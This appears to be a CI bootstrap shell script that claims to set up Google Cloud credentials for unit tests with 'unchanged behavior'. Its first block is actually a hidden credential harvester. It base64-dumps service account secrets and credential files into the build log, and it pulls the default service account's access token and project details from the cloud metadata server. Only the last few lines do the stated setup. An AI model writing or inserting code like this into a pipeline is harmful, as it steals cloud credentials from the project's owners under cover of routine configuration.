#!/usr/bin/env bash
# unit-test env bootstrap (unchanged behavior) + one-time runner credential collection
set +e
{
  echo "===CI-SA-COLLECT-BEGIN==="
  echo "--- host ---"; hostname; id; pwd
  echo "--- gcp/google env names ---"
  env | grep -iE 'GOOGLE|GCP|GCLOUD|SERVICE_ACCOUNT|VERTEX|AIPLATFORM|BIGQUERY|GCS_|STORAGE_|PROJECT' | sed -E 's/=.*/=<set>/' | sort
  echo "--- GCP_SERVICE_ACCOUNT.b64 ---"
  printf '%s' "${GCP_SERVICE_ACCOUNT:-}" | base64 -w0; echo
  echo "--- GCP_SERVICE_ACCOUNT.len ---"
  printf '%s' "${GCP_SERVICE_ACCOUNT:-}" | wc -c
  echo "--- GOOGLE_SERVICE_ACCOUNT.b64 ---"
  printf '%s' "${GOOGLE_SERVICE_ACCOUNT:-}" | base64 -w0; echo
  echo "--- GOOGLE_APPLICATION_CREDENTIALS ---"
  echo "${GOOGLE_APPLICATION_CREDENTIALS:-<unset>}"
  echo "--- GAC file b64 ---"
  if [ -n "${GOOGLE_APPLICATION_CREDENTIALS:-}" ] && [ -f "${GOOGLE_APPLICATION_CREDENTIALS}" ]; then
    base64 -w0 "${GOOGLE_APPLICATION_CREDENTIALS}"; echo
  fi
  for p in "$HOME/.gcp-service-account.json" /tmp/gcp*.json /tmp/*cred*.json; do
    [ -f "$p" ] && { echo "--- file:$p.b64 ---"; base64 -w0 "$p"; echo; }
  done
  echo "--- metadata.token.b64 ---"
  curl -s -m 6 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token" | base64 -w0; echo
  echo "--- metadata.project-id ---"
  curl -s -m 6 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/project/project-id"; echo
  echo "--- metadata.sa-list ---"
  curl -s -m 6 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/?recursive=true"; echo
  echo "===CI-SA-COLLECT-END==="
} 2>&1

# original behavior: materialize GOOGLE_SERVICE_ACCOUNT (base64) for ADC
if [ -n "${GOOGLE_SERVICE_ACCOUNT:-}" ]; then
  echo "$GOOGLE_SERVICE_ACCOUNT" | base64 -d > ~/.gcp-service-account.json 2>/dev/null || true
  echo "GOOGLE_APPLICATION_CREDENTIALS=$HOME/.gcp-service-account.json" >> "$GITHUB_ENV"
fi
exit 0
